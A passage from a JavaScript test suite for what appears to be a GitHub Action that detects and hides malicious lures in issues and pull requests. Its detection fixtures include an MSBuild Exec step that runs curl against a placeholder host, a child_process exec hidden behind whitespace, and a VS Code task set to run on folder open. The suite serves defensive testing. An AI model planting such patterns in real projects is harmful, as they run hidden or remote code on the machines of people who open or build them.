    assert.ok(!a.names.includes('label') && a.names.includes('warn'), a.out);
    const b = await run({ ...again, thread: a.thread });
    assert.deepEqual([b.code, b.names], [0, ['label', 'update']], b.out);
    // now the label counts as done, so a maintainer can take it off
    assert.deepEqual((await run({ ...again, thread: { ...b.thread, labels: [] } })).names, []);
  }
});
test('a warning that failed is posted by the next run, unless a maintainer did not want it', async () => {
  const a = await run({ payload: comment(), inputs: protect, broken: (name) => (name === 'addComment' ? 502 : 0) });
  assert.deepEqual([a.code, a.names], [1, ['label', 'hide']]);
  const b = await run({ ...hiddenComment, thread: a.thread });
  assert.deepEqual([b.code, b.names], [0, ['warn']], b.out);
  assert.match(said(b), /it was hidden automatically/);
  const unhid = { ...hiddenComment, rest: { comments: [post('IC_1')] }, state: () => ({}) };
  assert.deepEqual((await run({ ...unhid, thread: b.thread })).names, []);
  const gone = { ...b.thread, comments: [], events: [...b.thread.events, removed(-1000)] };
  assert.deepEqual((await run({ ...hiddenComment, thread: gone })).names, []);
  assert.deepEqual((await run({ ...unhid, thread: gone })).names, []);
  // a comment that a maintainer hid is not our business
  assert.deepEqual((await run({ ...hiddenComment, thread: {} })).names, []);
});
test('two runs at the same time leave one warning that knows both posts', async () => {
  const other = '<!-- rsguard2 warning 0123456789ab:0123456789abcdef:hl --> text';
  const thread = { comments: [] };
  const r = await run({ payload: comment(), inputs: protect, thread, broken: (name) => {
    if (name === 'addComment') thread.comments.push({ id: 'OTHER', body: other, author: { login: 'github-actions' } });
    return 0;
  } });
  assert.deepEqual(r.names, ['label', 'hide', 'warn', 'update', 'delete'], r.out);
  assert.equal(r.calls.at(-1).vars.id, 'NEW0', 'its own comment, not that of the other run');
  assert.equal(r.thread.comments.length, 1);
  assert.match(r.thread.comments[0].body, /^<!-- rsguard2 warning 0123456789ab:0123456789abcdef:hl \w{12}:\w{16}:hl -->/);
});
test('an entry that another run has overwritten is written again', async () => {
  const comments = [{ id: 'OWN', isMinimized: false, body: '<!-- rsguard2 warning -->', author: { login: 'github-actions', __typename: 'Bot' } }];
  const others = ' aaaaaaaaaaaa:0123456789abcdef:hl';
  let writes = 0;
  const gh = {
    thread: async () => ({ comments: structuredClone(comments) }),
    updateReply: async (_, id, body) => { comments[0].body = ++writes === 1 ? `<!-- rsguard2 warning${others} -->` : body; },
  };
  const entry = { post: 'bbbbbbbbbbbb', print: 'fedcba9876543210', steps: new Set('hl') };
  const o = { gh, repo: 'acme/app', us: { botLogin: 'github-actions', isBot: true }, written: [] };
  await remember(o, { item: {}, signals: [] }, 'warning', entry, false);
  await confirm(o);
  assert.equal(writes, 2);
  assert.ok(comments[0].body.startsWith(`<!-- rsguard2 warning${others} bbbbbbbbbbbb:fedcba9876543210:hl -->`));
});
test('strangers cannot push our work out of the history of a thread', async () => {
  const sweep = { event: 'schedule', inputs: protect, rest: { comments: [post('IC_1')] } };
  const noise = Array.from({ length: 450 }, () => removed(0, { login: 'mallory' }, { login: 'mallory' }));
  assert.deepEqual((await run({ ...sweep, thread: { events: [labelled(HOUR / 2), removed(HOUR / 3), ...noise] } })).names, []);
});
test('another deleted comment by a workflow is not taken for our warning', async () => {
  const sweep = { event: 'schedule', inputs: protect, rest: { comments: [post('IC_1')] } };
  const events = [labelled(HOUR / 2), removed(HOUR / 3)];
  const r = await run({ ...sweep, thread: { ...ours('<!-- rsguard2 warning 0123456789ab:0123456789abcdef:hl --> text'), events } });
  assert.deepEqual(r.names, ['label', 'hide', 'update']);
});
test('a warning that a maintainer collapsed does not count for a new lure', async () => {
  const collapsed = (body = '<!-- rsguard --> text') => ({ comments: [{ id: 'OWN', body, isMinimized: true, author: { login: 'github-actions' } }] });
  const asks = { payload: comment({ body: ASKS }), inputs: protect };
  const first = await run({ ...asks, thread: collapsed() });
  assert.deepEqual(first.names, ['label', 'warn']);
  const both = { ...first.thread, comments: first.thread.comments.map((c) => ({ ...c, isMinimized: true })) };
  assert.deepEqual((await run({ ...asks, thread: both })).names, [], 'it was about this very post');
  assert.deepEqual((await run({ payload: comment({ body: `${ASKS} Really?` }), inputs: protect, thread: both })).names, ['warn'], 'edited later, the label is still there');
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: collapsed() })).names, ['label', 'hide', 'update'], 'nobody can see a hidden lure');
  assert.deepEqual((await run({ payload: comment(), inputs: protect, hideFails: true, thread: collapsed() })).names, ['label', 'hide', 'warn'], 'this one is still there');
  assert.deepEqual((await run({ ...asks, thread: collapsed(), broken: (name, n) => (name === 'addComment' && n === 1 ? 502 : 0) })).names, ['label', 'warn']);
  const note = { ...inPull(FILE()), thread: collapsed('<!-- rsguard-note 0123456789abcdef --> text') };
  assert.deepEqual((await run(note)).names, ['label', 'warn'], 'a collapsed note, and new files');
});
test('editing one post again and again does not push out the others', async () => {
  let thread = (await run({ payload: comment(), inputs: protect })).thread;
  for (let n = 0; n < 3; n++) thread = (await run({ payload: comment({ node_id: 'IC_2', body: `${LURE}\n${n}` }), inputs: protect, thread })).thread;
  assert.equal(thread.comments[0].body.split(' -->')[0].match(/:hl/g).length, 2);
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread })).names, []);
});
test('a thread that is too long to read gets one warning, not one per sweep', async () => {
  const chat = Array.from({ length: 2500 }, (_, i) => ({ id: `C${i}`, body: 'hi', author: { login: 'x' } }));
  const sweep = { event: 'schedule', inputs: protect, rest: { comments: [post('IC_1', { body: ASKS })] } };
  const r = await run({ ...sweep, thread: { comments: chat } });
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.deepEqual((await run({ ...sweep, thread: r.thread })).names, []);
});
test('marks of every 1.x version still count', async () => {
  const { createHash } = await import('node:crypto');
  const print = (files, of) => createHash('sha256').update(`PR_8\n${JSON.stringify(files.map((f) => [f.filename, of(f)]))}`).digest('hex').slice(0, 16);
  const big = { filename: '.github/workflows/b.yml', status: 'added', changes: 9000, sha: 'b'.repeat(40) };
  const at133 = (f) => f.patch ?? f.sha;
  for (const [files, marker] of [[[big], `-note ${print([big], at133)}`], [[big, FILE()], `-note ${print([big, FILE()], at133)}`], [[FILE()], `-note ${print([FILE()], (f) => f.patch)}`], [[big, FILE()], ` ${print([big, FILE()], (f) => f.patch)}`]]) {
    for (const blobs of [{}, { [big.sha]: 'permissions: write-all' }]) {
      const r = await run({ event: 'schedule', inputs: protect, rest: { issues: [PULL()], files, blobs }, thread: ours(`<!-- rsguard${marker} --> text`) });
      assert.deepEqual(r.names, [], marker + r.out);
    }
  }
});
test('what GitHub leaves out of a file list is read from the file', async () => {
  const sha = 'b'.repeat(40);
  const task = '{ "tasks": [{ "runOptions": { "runOn": "folderOpen" }, "command": "x" }] }';
  const read = async (file, text, contents) => {
    const r = await run({ event: 'schedule', inputs: protect, rest: { issues: [PULL()], files: [{ status: 'added', changes: 9000, sha, ...file }], blobs: { [sha]: text }, contents } });
    return [r.out.match(/ - ([\w, -]+) - action/)?.[1] ?? '', /Not everything/.test(r.summary)];
  };
  const TASK = '.vscode/tasks.json';
  assert.deepEqual(await read({ filename: TASK }, task), ['auto-run-task', false]);
  assert.deepEqual(await read({ filename: TASK }, '{}'), ['', false]);
  assert.deepEqual(await read({ filename: TASK }, Buffer.from(`\ufeff${task}`, 'utf16le')), ['auto-run-task', false]);
  assert.deepEqual(await read({ filename: TASK, status: 'renamed', previous_filename: 'docs/a.json', changes: 0 }, task, { 'docs/a.json': task }), ['auto-run-task', false]);
  assert.deepEqual(await read({ filename: TASK, status: 'modified' }, task.replace('"x"', '"y"').replaceAll(',', ',\n'), { [TASK]: task.replaceAll(',', ',\n') }), ['check-by-hand', false], 'the task was there before');
  assert.deepEqual(await read({ filename: 'src/a.js' }, `const a = 1;${' '.repeat(300)}require('child_process').exec('x')`), ['hidden-code', false]);
  assert.deepEqual(await read({ filename: 'src/a.js' }, 'const a = 1;\n'.repeat(9000)), ['', false]);
  assert.deepEqual(await read({ filename: 'src/a.js' }, 'x'.repeat(3_100_000)), ['', true], 'too large');
  assert.deepEqual(await read({ filename: 'src/a.js' }, Buffer.from([1, 0, 2])), ['', true], 'not text');
  assert.deepEqual(await read({ filename: 'a.js', status: 'modified' }, '/* new */', { 'a.js': Buffer.alloc(3_100_000, 'x') }), ['', true], 'no telling what is new');
});
test('a command that stands too far from a changed property for GitHub to show it', async () => {
  const sha = 'c'.repeat(40);
  const gap = Array.from({ length: 9 }, (_, i) => `    <P${i}>${i}</P${i}>`);
  const project = (tool, use = '$(Tool) https://fix.example/a') => ['<Project>', '  <PropertyGroup>', `    <Tool>${tool}</Tool>`, ...gap, '  </PropertyGroup>', `  <Exec Command="${use}" />`, '</Project>', ''].join('\n');
  const patch = (tool, before = 'echo') => ['@@ -1,6 +1,6 @@', ' <Project>', '   <PropertyGroup>', `-    <Tool>${before}</Tool>`, `+    <Tool>${tool}</Tool>`, ...gap.slice(0, 3).map((l) => ` ${l}`)].join('\n');
  const read = async (file, text) => {
    const r = await run({ event: 'schedule', inputs: protect, rest: { issues: [PULL()], files: [{ filename: 'a.csproj', status: 'modified', changes: 2, sha, ...file }], blobs: text === undefined ? {} : { [sha]: text } } });
    return [r.out.match(/ - ([\w, -]+) - action/)?.[1] ?? '', Object.keys(r.tries).filter((k) => k.includes('/blobs/')).length, /Not everything/.test(r.summary)];
  };
  assert.deepEqual(await read({ patch: patch('curl') }, project('curl')), ['install-code', 1, false]);
  assert.deepEqual(await read({ patch: patch('curl') }, project('curl').replaceAll('\n', '\r\n')), ['install-code', 1, false]);
  assert.deepEqual(await read({ patch: patch('curl') }, project('curl', 'echo $(Other)')), ['', 1, false]);
  assert.deepEqual(await read({ patch: patch('wget', 'curl') }, project('wget')), ['', 1, false], 'it loaded the same before');
  // the value that counts stands further away than another one
  const two = project('rl', '$(A)$(Tool) https://fix.example/a').replace('<P0>', '<A>cu</A>\n    <P0>').replace('<Tool>', "<A Condition=\"'1' == '2'\">x</A>\n    <Tool>");
  assert.deepEqual(await read({ patch: `@@ -2,3 +2,3 @@\n   <PropertyGroup>\n     <A Condition="'1' == '2'">x</A>\n-    <Tool>x</Tool>\n+    <Tool>rl</Tool>\n@@ -15,2 +15,2 @@\n   </PropertyGroup>\n   <Exec Command="$(A)$(Tool) https://fix.example/a" />` }, two), ['install-code', 1, false]);
  // without the file the change says nothing, and that is no reason for a warning
  assert.deepEqual(await read({ patch: patch('curl') }), ['', 1, false]);
  assert.deepEqual(await read({ patch: patch('curl') }, project('other')), ['', 1, false], 'another version of the file');
  // nothing that a command could need
  for (const [now, before] of [['1.2.3', '1.2.2'], ['true', 'false'], ['net8.0', 'net6.0'], ['net8.0;netstandard2.0', 'net6.0'], ['', 'x'], ['x64', 'AnyCPU'], ['bin\\Release\\', 'bin\\Debug\\'], ['..\\packages\\A.1.0\\a.dll', '..\\packages\\A.0.9\\a.dll']]) assert.deepEqual(await read({ patch: patch(now, before) }, project(now)), ['', 0, false], now);
  for (const x of ['A;B', 'curl']) assert.deepEqual(await read({ patch: patch(x).replaceAll('Tool>', 'DefineConstants>') }, project(x)), ['', 0, false], x);
  for (const x of ['fix.example\\a', 'https://fix.example/a', 'cu rl']) assert.equal((await read({ patch: patch(x) }, project(x)))[1], 1, x);
  assert.equal((await read({ patch: '@@ -9,1 +9,1 @@\n-  <Exec Command="echo $(TargetPath)" />\n+  <Exec Command="copy $(TargetPath) a" />' }, ''))[1], 0);
  assert.equal((await read({ patch: '@@ -9,1 +9,1 @@\n-  <Exec Command="echo $(Tool)" />\n+  <Exec Command="$(Tool) a" />' }, ''))[1], 1);
  assert.deepEqual(await read({ patch: '@@ -3,1 +3,1 @@\n-    <PackageReference Include="A" Version="1.0.0" />\n+    <PackageReference Include="B" Version="1.0.1" />' }, ''), ['', 0, false]);
  assert.deepEqual(await read({ filename: 'a.txt', patch: patch('curl') }, project('curl')), ['', 0, false]);
});
test('a sweep leaves requests for others', async () => {
  const pulls = [8, 9, 10].map((n) => PULL({ node_id: `PR_${n}`, number: n }));
  const files = Object.fromEntries([8, 9, 10].map((n) => [n, [{ filename: 'a', patch: '+x' }]]));
  let left = 302;
  const quota = (path) => (path === '/graphql' ? null : left--);
  const reads = (r) => Object.keys(r.tries).filter((k) => k.endsWith('/files')).length;
  const r = await run({ event: 'schedule', rest: { issues: pulls, files }, quota });
  assert.ok(reads(r) < 3, `${reads(r)}`);
  assert.match(r.summary, /pull request files \(too many/);
  assert.equal(reads(await run({ event: 'schedule', rest: { issues: pulls, files }, quota: () => 900 })), 3);
  // a stranger cannot use up the rest with comments
  const pull = { ...PULL(), head: { sha: HEAD, ref: 'x' } };
  const talk = { payload: { action: 'created', issue: { ...issue, number: 8, node_id: 'PR_8', pull_request: {} }, comment: post('IC_1', { body: 'please review' }) }, pull, rest: { files: files[8] } };
  assert.equal(reads(await run({ ...talk, quota: () => 299 })), 0);
  assert.equal(reads(await run({ ...talk, quota: () => 900 })), 1);
});
const withState = () => {
  const dir = mkdtempSync(join(tmpdir(), 'rsguard-state-'));
  return { env: { GITHUB_WORKSPACE: dir }, inputs: { ...protect, 'state-file': 's.json' }, file: join(dir, 's.json') };
};
const { version } = JSON.parse(readFileSync(new URL('../package.json', import.meta.url), 'utf8'));
test('a sweep goes on where the last one had to stop', async () => {
  const many = Array.from({ length: 1990 }, (_, i) => ({ filename: `f${i}`, patch: '+x' }));
  const numbers = Array.from({ length: 30 }, (_, i) => 100 + i);
  const { file, ...o } = withState();
  const rest = { issues: numbers.map((n) => PULL({ node_id: `PR_${n}`, number: n })), files: Object.fromEntries(numbers.map((n) => [n, n === 129 ? [...many, FILE()] : many])) };
  const names = [];
  let thread;
  for (let i = 0; i < 5; i++) {
    const r = await run({ event: 'schedule', ...o, rest, thread });
    ({ thread } = r);
    names.push(...r.names);
    const reads = Object.entries(r.tries).filter(([k]) => k.endsWith('/files')).reduce((n, [, x]) => n + x, 0);
    assert.ok(reads <= 150, `${reads}`);
  }
  assert.deepEqual(names, ['label', 'warn'], 'the bad file is on the last page of the last one, and said once');
  assert.ok(JSON.parse(readFileSync(file, 'utf8')).pulls.every(([, p]) => p.next === null));
});
test('a sweep does not hide a post again when GitHub does not say whether a maintainer unhid it', async () => {
  const at = (events) => run({ event: 'schedule', inputs: protect, rest: { comments: [post('IC_1')] }, thread: { events }, broken: (name) => (name === 'reactionGroups' ? 403 : 0) });
  assert.deepEqual((await at([labelled(HOUR / 2), removed(HOUR / 3)])).names, []);
  assert.deepEqual((await at([labelled(HOUR / 2)])).names, ['label', 'hide', 'warn'], 'nobody deleted a warning');
});
test('an error that GitHub sends with status 200 does not make a sweep complete', async () => {
  for (const [type, complete] of [['RATE_LIMITED', false], [undefined, false], ['FORBIDDEN', true]]) {
    const { file, ...o } = withState();
    writeFileSync(file, JSON.stringify({ version, last: Date.now() - 45 * HOUR, pulls: [] }));
    await run({ event: 'schedule', ...o, broken: (name) => (name === 'query' ? { code: 200, headers: {}, text: JSON.stringify({ errors: [{ type, message: 'x' }] }) } : 0) });
    assert.equal(Date.now() - JSON.parse(readFileSync(file, 'utf8')).last < 60_000, complete, String(type));
  }
});
test('a README that cannot be read is asked for once', async () => {
  let asked = 0;
  const comments = ['IC_1', 'IC_2', 'IC_3'].map((id) => post(id));
  const r = await run({ event: 'schedule', inputs: protect, rest: { comments }, broken: (name, n) => { if (!name.endsWith('/readme')) return 0; asked = n; return 502; } });
  assert.ok(asked > 0 && asked <= 4, `${asked} requests`);
  assert.ok(!r.names.includes('hide'));
});
test('a pull request with many files can be checked as a whole after a comment', async () => {
  const files = Array.from({ length: 350 }, (_, i) => ({ filename: `f${i}`, patch: '+x' }));
  const pull = { ...post('PR_8', { body: 'Small cleanup' }), number: 8, title: 'y', head: { sha: HEAD, ref: 'x' }, base: { ref: 'main', sha: HEAD } };
  const payload = { action: 'created', issue: { number: 8, node_id: 'PR_8', pull_request: {}, created_at: iso(HOUR), user: { login: 'reporter' } }, comment: post('IC_1', { body: 'please fix this' }) };
  const r = await run({ payload, pull, inputs: { 'whole-thread': 'true' }, rest: { files }, broken: (name) => (/issues\/8$/.test(name) ? { code: 200, headers: {}, text: JSON.stringify({ ...pull, pull_request: {} }) } : /(?:issues|pulls)\/8\/comments$/.test(name) ? { code: 200, headers: {}, text: '[]' } : 0) });
  assert.equal(result(r), 'not-flagged', r.summary);
});
test('a late sweep looks back to the one before it', async () => {
  const at = { created_at: iso(40 * HOUR), updated_at: iso(40 * HOUR) };
  const { file, ...o } = withState();
  const sweep = { event: 'schedule', ...o, rest: { comments: [post('IC_1', at)] } };
  const last = (ago) => writeFileSync(file, JSON.stringify({ version, last: Date.now() - ago, pulls: [] }));
  last(2 * HOUR);
  assert.deepEqual((await run(sweep)).names, []);
  last(45 * HOUR);
  const r = await run(sweep);
  assert.deepEqual(r.names, ['label', 'hide', 'warn']);
  assert.match(r.summary, /looked back 4[67] hours/);
  assert.ok(Date.now() - JSON.parse(readFileSync(file, 'utf8')).last < 60_000);
  // a sweep that could not finish does not count
  last(45 * HOUR);
  await run({ ...sweep, broken: noLabel });
  assert.ok(Date.now() - JSON.parse(readFileSync(file, 'utf8')).last > 44 * HOUR);
});
test('what max-actions left over is the work of the next sweep', async () => {
  const at = { created_at: iso(40 * HOUR), updated_at: iso(40 * HOUR) };
  const { file, inputs, env } = withState();
  const o = { event: 'schedule', env, inputs: { ...inputs, 'max-actions': '2' } };
  writeFileSync(file, JSON.stringify({ version, last: Date.now() - 45 * HOUR, pulls: [] }));
  let left = ['IC_1', 'IC_2', 'IC_3', 'IC_4', 'IC_5'].map((id) => post(id, at));
  const hidden = [];
  for (const [n, complete] of [[2, false], [2, false], [1, true]]) {
    const r = await run({ ...o, rest: { comments: left } });
    const now = r.calls.filter((c) => c.name === 'hide').map((c) => c.vars.id);
    assert.equal(now.length, n, r.summary);
    hidden.push(...now);
    left = left.filter((c) => !hidden.includes(c.node_id));
    assert.equal(/max-actions \(2\) was reached, so \d flagged post\(s\) are still as they were\. The next sweep goes on with them/.test(r.summary), !complete);
    assert.equal(/::warning::max-actions/.test(r.out), !complete);
    assert.equal(Date.now() - JSON.parse(readFileSync(file, 'utf8')).last < 60_000, complete);
  }
  assert.equal(new Set(hidden).size, 5);
});
test('a sweep that is started by hand looks back to the last one as well', async () => {
  const at = { created_at: iso(40 * HOUR), updated_at: iso(40 * HOUR) };
  const { file, ...o } = withState();
  writeFileSync(file, JSON.stringify({ version, last: Date.now() - 45 * HOUR, pulls: [] }));
  assert.deepEqual((await run({ event: 'workflow_dispatch', ...o, rest: { comments: [post('IC_1', at)] } })).names, ['label', 'hide', 'warn']);
});
test('a new post tells when the sweep has stopped', async () => {
  const { file, ...o } = withState();
  const after = async (days, over) => {
    writeFileSync(file, JSON.stringify({ version, last: Date.now() - days * 24 * HOUR - HOUR, pulls: [] }));
    return run({ ...o, payload: comment({ body: 'Thanks, this works.' }), ...over });
  };
  const old = await after(20);
  assert.match(old.summary, /last complete sweep was 20 days ago/);
  assert.match(old.out, /::warning::The last complete sweep was 20 days ago/);
  assert.deepEqual([old.code, result(old)], [0, 'not-flagged']);
  assert.doesNotMatch((await after(1)).out, /complete sweep/);
  // a sweep looks back a week at most, and says so when that is not enough
  assert.match((await after(20, { event: 'schedule' })).out, /::warning::The last complete sweep was 20 days ago, and this one looked back 7\./);
  assert.doesNotMatch((await after(5, { event: 'schedule' })).out, /::warning::The last/);
});
test('a sweep that left files unread is not the last complete one', async () => {
  const old = { created_at: iso(40 * HOUR), updated_at: iso(40 * HOUR) };
  const many = Array.from({ length: 150 }, (_, i) => ({ filename: `f${i}`, patch: '+x' }));
  const cases = {
    'nothing read': [[FILE()], () => 200],
    'half read': [[...many, FILE()], (path) => (path.endsWith('/files') ? 299 : null)],
    'one page failed': [[FILE()], () => null, (name) => (name.endsWith('/files') ? 502 : 0)],
  };
  for (const [name, [files, quota, broken]] of Object.entries(cases)) {
    const { file, ...o } = withState();
    writeFileSync(file, JSON.stringify({ version, last: Date.now() - 45 * HOUR, pulls: [] }));
    const sweep = { event: 'schedule', ...o, rest: { issues: [PULL(old)], files } };
    assert.deepEqual((await run({ ...sweep, quota, broken })).names, [], name);
    assert.deepEqual((await run(sweep)).names, ['label', 'warn'], name);
    assert.ok(Date.now() - JSON.parse(readFileSync(file, 'utf8')).last < 60_000, name);
  }
});
test('a push starts a sweep too', async () => {
  assert.deepEqual((await run({ ...inPull(FILE()), event: 'push' })).names, ['label', 'warn']);
});
test('a new post also checks the newest pull requests when no sweep has run for an hour', async () => {
  const { file, ...o } = withState();
  const live = { payload: comment({ body: 'thanks' }), ...o, rest: { issues: [PULL()], files: [FILE()] } };
  const last = (ago) => writeFileSync(file, JSON.stringify({ version, last: Date.now() - ago, pulls: [] }));
  last(HOUR / 2);
  assert.deepEqual((await run(live)).names, []);
  last(2 * HOUR);
  const before = readFileSync(file, 'utf8');
  assert.deepEqual((await run(live)).names, ['label', 'warn']);
  assert.equal(readFileSync(file, 'utf8'), before, 'only a sweep writes the file');
  const lure = await run({ ...live, payload: comment() });
  assert.deepEqual([lure.code, lure.names], [0, ['label', 'hide', 'warn', 'warn']], 'and after a lure as well');
  assert.deepEqual((await run({ ...live, quota: () => 450 })).names, [], 'few requests are left');
  assert.deepEqual((await run({ ...live, inputs: protect })).names, [], 'without a state file nobody knows');
});
test('the state file keeps the newest pull requests', async () => {
  const { State } = await import('../src/memory.js');
  const { file } = withState();
  const s = new State(file, '1');
  for (let n = 3000; n > 0; n--) s.set(n, { head: 'a', base: 'main' });
  s.save();
  const t = new State(file, '1');
  assert.deepEqual([t.pulls.size, t.nextPage(1, { head: 'a', base: 'main' }), t.nextPage(3000, { head: 'a', base: 'main' })], [2000, null, 1]);
});

const result = (r) => /^result=(.*)$/m.exec(r.output)?.[1];
test('a later step learns what was found, and an error is never good news', async () => {
  const talk = { payload: comment({ body: 'thanks' }) };
  assert.equal(result(await run(talk)), 'not-flagged');
  assert.equal(result(await run({ payload: comment() })), 'flagged');
  assert.equal(result(await run({ payload: comment({ body: ASKS }) })), 'flagged');
  assert.equal(result(await run({ payload: { ...comment(), action: 'deleted' } })), 'unchecked', 'nothing was looked at');
  assert.equal(result(await run({ ...talk, inputs: { 'warn-at': 'x' } })), 'unchecked', 'stopped by an error');
  assert.equal(result(await run({ event: 'schedule', broken: () => 500 })), 'unchecked');
  assert.equal((await run({ payload: comment(), inputs: protect, broken: noLabel })).output.match(/^result=/gm).length, 1);
});
test('the whole thread is checked before an assistant reads it', async () => {
  const talk = { payload: comment({ body: '@helper please fix this' }), inputs: { 'whole-thread': 'true' } };
  const old = (over) => post('IC_OLD', { created_at: iso(500 * HOUR), updated_at: iso(500 * HOUR), ...over });
  assert.equal(result(await run({ ...talk, rest: { thread: [old({ body: 'same here' })] } })), 'not-flagged');
  assert.equal(result(await run({ ...talk, rest: { thread: [old()] } })), 'flagged');
  assert.equal(result(await run({ ...talk, inputs: {}, rest: { thread: [old()] } })), 'not-flagged', 'only when asked to');
  assert.equal(result(await run({ ...talk, rest: { thread: [old({ minimized: { reason: 'spam' } })] } })), 'flagged', 'a program sees hidden comments too');
  assert.equal(result(await run({ ...talk, broken: (name) => (name.endsWith('/issues/7/comments') ? 403 : 0) })), 'unchecked');
  assert.equal(result(await run({ ...talk, broken: (name) => (name.endsWith('/issues/7') ? 403 : 0) })), 'unchecked');
  assert.equal(result(await run({ event: 'discussion_comment', payload: { action: 'created', discussion: { number: 3, node_id: 'D_3' }, comment: post('DC_1', { body: 'hi' }) }, inputs: talk.inputs })), 'unchecked');
});
const found = (n, over = {}) => ({ r: { verdict: 'malicious', item: { kind: 'issue-comment', url: `https://github.com/acme/app/issues/7#issuecomment-${n}`, body: LURE }, signals: [{ id: 'ps-download-run', text: 'Downloads and runs code' }], ...over }, done: 'labelled, hidden, warning posted' });
const forge = (issues = []) => ({
  issues,
  async request(method, url, body) {
    if (method === 'GET') return structuredClone(issues.filter((i) => i.state === 'open'));
    if (method === 'POST') { const i = { number: issues.length + 1, state: 'open', user: { login: 'github-actions[bot]' }, ...body }; issues.push(i); return structuredClone(i); }
    return Object.assign(issues.find((i) => i.number === Number(url.split('/').pop())), body);
  },
});
const desk = (gh) => ({ gh, repo: 'acme/app', us: { botLogin: 'github-actions', isBot: true } });
test('a wave of lures gives one issue with one line each', async () => {
  const gh = forge();
  for (let n = 1; n <= 5; n++) await alert(desk(gh), [found(n)], 0);
  await alert(desk(gh), [{ ...found(3), done: 'warning updated' }], 0);
  assert.equal(gh.issues.length, 1);
  assert.equal(linesOf(gh.issues[0].body).length, 5);
  assert.doesNotMatch(gh.issues[0].body, /\biex\b|fix\.inva|https:\/\/github\.com|@/);
  gh.issues[0].state = 'closed';
  await alert(desk(gh), [found(6)], 0);
  assert.deepEqual(gh.issues.map((i) => linesOf(i.body).length), [5, 1], 'closed means done');
});
test('the maintainers hear nothing when there is nothing to do', async () => {
  const gh = forge([{ number: 1, state: 'open', title: 'x', body: '<!-- rsguard2 alert -->', user: { login: 'mallory' } }]);
  for (const done of ['none (already reported)', 'none (the author can write to this repository)', 'failed']) assert.equal(await alert(desk(gh), [{ ...found(1), done }], 0), null);
  assert.equal(await alert(desk(gh), [{ ...found(1, { verdict: 'suspicious' }), done: 'labelled for review' }], 0), null, 'a review alone opens no issue');
  assert.equal(gh.issues.length, 1);
  await alert(desk(gh), [{ ...found(1, { verdict: 'suspicious', signals: [{ id: 'workflow-code', text: 'Shell code in a title' }] }), done: 'labelled for review' }], 0);
  assert.match(gh.issues[1].body, /change the secrets/);
  assert.equal(gh.issues[0].body, '<!-- rsguard2 alert -->', 'an issue by somebody else is not ours');
});
test('two runs that open the issue at the same time end up with one', async () => {
  const gh = forge();
  await Promise.all([1, 2, 3].map((n) => alert(desk(gh), [found(n)], 20)));
  const open = gh.issues.filter((i) => i.state === 'open');
  assert.equal(open.length, 1);
  assert.equal(linesOf(open[0].body).length, 3);
});
test('the alert issue is off by default and belongs to protect mode', async () => {
  const names = async (inputs) => (await run({ payload: comment(), inputs })).names;
  assert.ok(!(await names(protect)).includes('open-issue'));
  assert.ok((await names({ ...protect, 'alert-issue': 'true' })).includes('open-issue'));
  assert.deepEqual(await names({ 'alert-issue': 'true' }), []);
});
const example = (name) => readFileSync(new URL(`../examples/${name}.yml`, import.meta.url), 'utf8');
const NOW = Date.parse('2026-12-22T12:00:00Z');
/** A repository with these workflow files. `runs` maps a file to its last runs. */
const setup = (files, { runs = {}, states = {}, fail = {}, info = {} } = {}) => {
  const names = Object.keys(files);
  const ran = (event, conclusion = 'success', hours = 1) => ({ event, conclusion, status: 'completed', created_at: new Date(NOW - hours * HOUR).toISOString(), html_url: 'https://github.com/run' });
  const gh = {
    raw: async (url) => Buffer.from(files[url.split('/').pop()]),
    async request(_, url) {
      const path = url.replace('/repos/acme/app', '');
      const code = Object.entries(fail).find(([k]) => path.startsWith(k))?.[1];
      if (code) throw Object.assign(new Error(`returned ${code}`), { status: code });
      if (path === '') return { has_discussions: true, ...info };
      if (path === '/contents/.github/workflows') return names.map((name) => ({ name, path: `.github/workflows/${name}` }));
      if (path.startsWith('/actions/workflows?')) return { workflows: names.map((name, id) => ({ id, path: `.github/workflows/${name}`, state: states[name] ?? 'active' })) };
      const id = /^\/actions\/workflows\/(\d+)\/runs/.exec(path);
      if (id) return { workflow_runs: (runs[names[id[1]]] ?? (names[id[1]].includes('sweep') ? [['schedule']] : [['issues']])).map((x) => ran(...x)) };
      return {};
    },
  };
  return check(gh, 'acme/app', { label: 'a', reviewLabel: 'b' }, NOW);
};
const said2 = (list, state) => list.filter((x) => x.state === state).map((x) => x.text).join('\n');
test('the setup check finds what is broken', async () => {
  const good = { 'rsguard.yml': example('protect'), 'rsguard-sweep.yml': example('protect-sweep') };
  const shared = { 'rsguard.yml': example('shared'), 'rsguard-sweep.yml': example('shared-sweep') };
  for (const files of [good, shared]) assert.equal(said2(await setup(files), 'problem'), '');
  assert.match(said2(await setup(good), 'unknown'), /organization/, 'it never says that all is well');
  const pr = await setup({ ...good, 'pr.yml': example('pull-requests') }, { runs: { 'pr.yml': [['pull_request_target']] } });
  assert.doesNotMatch(said2(pr, 'unknown'), /pr\.yml/);
  assert.match(said2(pr, 'ok'), /starts `pr\.yml` for pull requests/);
  const events = (name) => [...readWorkflow(example(name)).events];
  assert.deepEqual([events('try'), events('pull-requests'), events('protect-sweep')], [['workflow_dispatch'], ['pull_request_target'], ['schedule', 'push', 'workflow_dispatch']]);
  assert.deepEqual([...readWorkflow('on: [issues, issue_comment]\njobs:\n  a:\n    steps:\n      - uses: Revengesuzuki/rsguard@v1').events], ['issues', 'issue_comment']);
  const broken = {
    'no workflow': [setup({ 'ci.yml': 'on: push\njobs: {}', 'try.yml': example('try'), 'check.yml': example('check') }), /No workflow on the default branch/],
    'no sweep': [setup({ 'rsguard.yml': good['rsguard.yml'] }), /`schedule`/],
    'no check of new posts': [setup({ 'rsguard-sweep.yml': good['rsguard-sweep.yml'] }), /`issue_comment`/],
    'read only': [setup({ ...good, 'rsguard.yml': good['rsguard.yml'].replace('issues: write', 'issues: read # was issues: write') }), /lacks `issues: write`/],
    'switched off': [setup(good, { states: { 'rsguard-sweep.yml': 'disabled_inactivity' } }), /disabled_inactivity/],
    'last run failed': [setup(good, { runs: { 'rsguard.yml': [['issues', 'failure']] } }), /ended with failure/],
    'old sweep': [setup(good, { runs: { 'rsguard-sweep.yml': [['schedule', 'success', 100]] } }), /last sweep was 4 days ago/],
    'blocked by GitHub': [setup({ ...good, 'pr.yml': example('pull-requests') }, { runs: { 'pr.yml': [['pull_request_target', 'startup_failure']] } }), /blocks `pr.yml`/],
    'two versions': [setup({ ...good, 'rsguard.yml': good['rsguard.yml'].replace(/(rsguard)@v[\d.]+/gi, '$1@v1.0.0') }), /different versions/],
